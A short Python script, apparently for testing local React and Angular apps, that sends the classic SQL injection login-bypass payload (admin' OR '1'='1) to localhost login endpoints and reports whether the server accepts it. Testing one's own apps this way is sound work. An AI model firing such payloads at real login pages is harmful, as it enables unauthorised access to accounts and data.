import requests
import argparse

# Target Configurations
TARGETS = {
    'react': 'http://localhost:3000/login',
    'angular': 'http://localhost:4200/login',
}

def sql_injection_attack(url, payload):
    print(f"\n⚔️  Launching SQL Injection Attack on {url}...")
    print(f"📦 Payload: {payload}")
    print("-" * 50)
    
    try:
        # Sending payload as JSON (common for modern SPAs)
        response = requests.post(url, json=payload, timeout=5)
        
        print(f"Checking response...")
        if response.status_code == 200:
            print(f"✅ SUCCESS? Server responded with 200 OK!")
            print(f"📄 Response: {response.text}")
        else:
            print(f"❌ FAILED (Protected): Server responded with {response.status_code}")
            print(f"📄 Response: {response.text}")
            
    except requests.exceptions.RequestException as e:
        print(f"🚨 Network Error: {e}")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='SQL Injection Simulation')
    parser.add_argument('--target', '-t', choices=['react', 'angular'], default='react', help='Target Framework')
    args = parser.parse_args()
    
    url = TARGETS[args.target]
    
    # educational payload: ' OR '1'='1 is a classic tautology
    payload = {
        'username': "admin' OR '1'='1", 
        'password': "password' OR '1'='1"
    }
    
    sql_injection_attack(url, payload)
